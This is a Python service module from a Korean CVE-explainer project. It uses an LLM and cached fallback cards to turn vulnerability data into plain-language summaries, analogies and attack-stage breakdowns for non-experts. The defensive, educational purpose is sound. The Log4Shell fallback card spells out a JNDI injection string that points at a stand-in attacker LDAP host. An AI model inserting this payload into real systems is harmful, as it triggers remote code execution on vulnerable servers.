"""
AI-FR03-01: CVE 카드 생성 서비스 (한국어 요약 + 비유 + 단계 설명)
LLM을 호출하여 비전문가도 이해할 수 있는 설명을 생성한다.
DB 캐시: ai_cards 테이블에 저장하여 동일 CVE 재조회 시 LLM 미호출.
"""
import json
import httpx
from datetime import datetime, timezone
from typing import List, Optional
from app.core.config import LLM_API_KEY, LLM_API_URL, LLM_MODEL, FALLBACK_CVE_IDS
from app.core.logger import get_logger
from app.schemas.cve_card import CveCardResponse, AttackStage
from app.services.nvd_fetcher import fetch_cve_detail
from app.services.epss_fetcher import fetch_epss
from app.services.kev_fetcher import fetch_kev_set
from app.models.database import get_connection

logger = get_logger(__name__)

# 오프라인 폴백 카드 (데모 보장용, FR-03 비기능 요건)
FALLBACK_CARDS = {
    "CVE-2021-44228": CveCardResponse(
        cve_id="CVE-2021-44228",
        summary_ko="Apache Log4j 라이브러리의 로그 처리 과정에서 외부 서버로 연결을 유도하는 특수 문자열을 삽입해 원격 코드를 실행할 수 있습니다.",
        analogy_ko="마치 편지에 '이 주소로 연락하세요'라는 메모를 숨겨 놓으면, 편지를 받은 사람이 나도 모르게 해커의 서버에 연결되는 것과 같습니다.",
        stages=[
            AttackStage(step=1, title="공격자 준비", description="악성 LDAP 서버와 페이로드 준비", is_vulnerable=False),
            AttackStage(step=2, title="페이로드 삽입", description="${jndi:ldap://attacker.com/a} 형태의 문자열을 로그에 기록되는 입력값에 삽입", is_vulnerable=True),
            AttackStage(step=3, title="Log4j 처리", description="Log4j가 JNDI 조회를 수행하며 공격자 서버에 연결", is_vulnerable=True),
            AttackStage(step=4, title="원격 코드 실행", description="공격자 서버에서 악성 Java 클래스 로드 및 서버에서 실행", is_vulnerable=True),
            AttackStage(step=5, title="시스템 장악", description="공격자가 서버 내에서 명령 실행 가능 상태", is_vulnerable=False),
        ],
        cvss=10.0,
        epss=0.97,
        kev=True,
        published_date=None,
        nvd_url="https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
        ai_generated=False,
    ),
    "CVE-2024-6387": CveCardResponse(
        cve_id="CVE-2024-6387",
        summary_ko="OpenSSH 서버에서 로그인 시간 초과 처리 중 경쟁 조건이 발생해 인증 없이 원격 코드 실행이 가능합니다.",
        analogy_ko="은행 창구에 여러 번 동시에 접근해 직원이 혼란한 틈을 타 금고를 여는 것과 같습니다.",
        stages=[
            AttackStage(step=1, title="연결 시도", description="공격자가 SSH 서버에 대량 연결을 맺음", is_vulnerable=False),
            AttackStage(step=2, title="타임아웃 유도", description="LoginGraceTime 내에 인증을 완료하지 않아 타임아웃 신호 발생", is_vulnerable=True),
            AttackStage(step=3, title="경쟁 조건 발생", description="SIGALRM 핸들러와 메인 스레드가 동시에 같은 메모리 영역 접근", is_vulnerable=True),
            AttackStage(step=4, title="힙 손상", description="타이밍 조작으로 힙 메모리 구조 변조 성공", is_vulnerable=True),
            AttackStage(step=5, title="원격 코드 실행", description="손상된 메모리를 통해 root 권한으로 명령 실행", is_vulnerable=False),
        ],
        cvss=8.1,
        epss=0.08,
        kev=False,
        published_date=None,
        nvd_url="https://nvd.nist.gov/vuln/detail/CVE-2024-6387",
        ai_generated=False,
    ),
}

_SYSTEM_PROMPT = """You are a cybersecurity expert and educator.
Explain CVE vulnerabilities in Korean (한국어) so that non-experts (financial infrastructure managers) can understand them.
You MUST respond ONLY with a valid JSON object. No markdown, no code fences, no explanation outside JSON.
ALL text values inside the JSON MUST be written in Korean (한국어). Do NOT use English in summary_ko, analogy_ko, or stage titles/descriptions."""

_USER_PROMPT_TEMPLATE = """Analyze the following CVE and respond ONLY with a JSON object in the exact format below.
Every string value MUST be in Korean (한국어). Do not use English anywhere in the response.

CVE ID: {cve_id}
English description: {summary_en}

Required JSON format (respond with ONLY this JSON, nothing else):
{{
  "summary_ko": "한국어로 3문장 이내 요약",
  "analogy_ko": "일상적인 비유로 2문장 이내 설명 (한국어)",
  "stages": [
    {{"step": 1, "title": "한국어 단계 제목", "description": "한국어 단계 설명", "is_vulnerable": false}},
    {{"step": 2, "title": "한국어 단계 제목", "description": "한국어 단계 설명", "is_vulnerable": true}},
    {{"step": 3, "title": "한국어 단계 제목", "description": "한국어 단계 설명", "is_vulnerable": true}}
  ]
}}

stages must have 3 to 6 steps describing the attack flow. is_vulnerable=true marks the actual vulnerable step(s).
IMPORTANT: All title and description values must be in Korean."""


def _get_cached_card(cve_id: str) -> Optional[CveCardResponse]:
    """DB에서 캐시된 AI 카드를 조회한다."""
    try:
        with get_connection() as conn:
            row = conn.execute(
                "SELECT * FROM ai_cards WHERE cve_id=?", (cve_id,)
            ).fetchone()
        if row:
            stages = [AttackStage(**s) for s in json.loads(row["stages_json"] or "[]")]
            return CveCardResponse(
                cve_id=cve_id,
                summary_ko=row["summary_ko"] or "",
                analogy_ko=row["analogy_ko"] or "",
                stages=stages,
                cvss=None,
                epss=None,
                kev=False,
                published_date=None,
                nvd_url=f"https://nvd.nist.gov/vuln/detail/{cve_id}",
                ai_generated=True,
            )
    except Exception as e:
        logger.warning(f"AI 카드 캐시 조회 실패: {e}")
    return None


def _save_card_to_cache(cve_id: str, card: CveCardResponse) -> None:
    """생성된 AI 카드를 DB에 저장한다."""
    try:
        stages_json = json.dumps([s.model_dump() for s in card.stages], ensure_ascii=False)
        now = datetime.now(timezone.utc).isoformat()
        with get_connection() as conn:
            conn.execute(
                """INSERT INTO ai_cards (cve_id, summary_ko, analogy_ko, stages_json, cached_at)
                   VALUES (?, ?, ?, ?, ?)
                   ON CONFLICT(cve_id) DO UPDATE SET
                   summary_ko=excluded.summary_ko,
                   analogy_ko=excluded.analogy_ko,
                   stages_json=excluded.stages_json,
                   cached_at=excluded.cached_at""",
                (cve_id, card.summary_ko, card.analogy_ko, stages_json, now),
            )
    except Exception as e:
        logger.warning(f"AI 카드 캐시 저장 실패: {e}")


async def generate_card(cve_id: str) -> CveCardResponse:
    """CVE 카드를 생성한다. 폴백 → DB 캐시 → LLM 호출 순서."""
    # 1. 오프라인 폴백 확인
    if cve_id in FALLBACK_CARDS:
        card = FALLBACK_CARDS[cve_id]
        # EPSS/KEV는 실시간으로 보강 시도
        try:
            epss_map = await fetch_epss([cve_id])
            kev_set = await fetch_kev_set()
            card.epss = epss_map.get(cve_id, card.epss)
            card.kev = cve_id in kev_set
        except Exception:
            pass
        return card

    # 2. DB 캐시 확인
    cached = _get_cached_card(cve_id)
    if cached:
        logger.info(f"AI 카드 캐시 히트: {cve_id}")
        # EPSS/KEV 실시간 보강
        try:
            epss_map = await fetch_epss([cve_id])
            kev_set = await fetch_kev_set()
            cached.epss = epss_map.get(cve_id, cached.epss)
            cached.kev = cve_id in kev_set
        except Exception:
            pass
        return cached

    # 3. NVD에서 원본 데이터 수집
    nvd_data = await fetch_cve_detail(cve_id)
    if not nvd_data:
        raise ValueError(f"{cve_id} 를 NVD에서 찾을 수 없습니다.")

    # 3. EPSS, KEV 병렬 조회
    epss_map = await fetch_epss([cve_id])
    kev_set = await fetch_kev_set()

    # 5. LLM 호출로 한국어 카드 생성
    stages, summary_ko, analogy_ko = await _call_llm(
        cve_id=cve_id,
        summary_en=nvd_data.get("summary_en", ""),
    )

    from datetime import date
    pub_str = nvd_data.get("published_date", "")
    pub_date = None
    if pub_str:
        try:
            pub_date = date.fromisoformat(pub_str)
        except ValueError:
            pass

    card = CveCardResponse(
        cve_id=cve_id,
        summary_ko=summary_ko,
        analogy_ko=analogy_ko,
        stages=stages,
        cvss=nvd_data.get("cvss"),
        epss=epss_map.get(cve_id, 0.0),
        kev=cve_id in kev_set,
        published_date=pub_date,
        nvd_url=nvd_data.get("nvd_url", f"https://nvd.nist.gov/vuln/detail/{cve_id}"),
        ai_generated=True,
    )
    # DB에 캐시 저장
    _save_card_to_cache(cve_id, card)
    return card


async def _call_llm(cve_id: str, summary_en: str):
    """LLM API를 호출해 한국어 카드 내용을 생성한다."""
    if not LLM_API_URL or not LLM_API_KEY:
        logger.warning("LLM 설정 없음 — 기본 텍스트 반환")
        return _default_stages(), f"{cve_id}: LLM 미설정 상태입니다.", "LLM API Key 또는 URL이 설정되지 않았습니다."

    prompt = _USER_PROMPT_TEMPLATE.format(cve_id=cve_id, summary_en=summary_en)
    payload = {
        "model": LLM_MODEL,
        "messages": [
            {"role": "system", "content": _SYSTEM_PROMPT},
            {"role": "user", "content": prompt},
        ],
        "temperature": 0.3,
        "max_tokens": 1000,
    }
    headers = {"Authorization": f"Bearer {LLM_API_KEY}", "Content-Type": "application/json"}
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            resp = await client.post(LLM_API_URL, json=payload, headers=headers)
            resp.raise_for_status()
            content = resp.json()["choices"][0]["message"]["content"]
            parsed = json.loads(content)
            stages = [AttackStage(**s) for s in parsed.get("stages", [])]
            return stages, parsed.get("summary_ko", ""), parsed.get("analogy_ko", "")
    except Exception as e:
        logger.warning(f"LLM 호출 실패: {e}")
        return _default_stages(), f"{summary_en[:100]}...", "LLM 호출 중 오류가 발생했습니다."


def _default_stages() -> List[AttackStage]:
    return [
        AttackStage(step=1, title="초기 접근", description="공격자가 취약한 서비스에 접근합니다.", is_vulnerable=False),
        AttackStage(step=2, title="취약점 트리거", description="취약점이 존재하는 코드 경로를 실행합니다.", is_vulnerable=True),
        AttackStage(step=3, title="권한 획득", description="공격자가 시스템 권한을 획득합니다.", is_vulnerable=True),
    ]
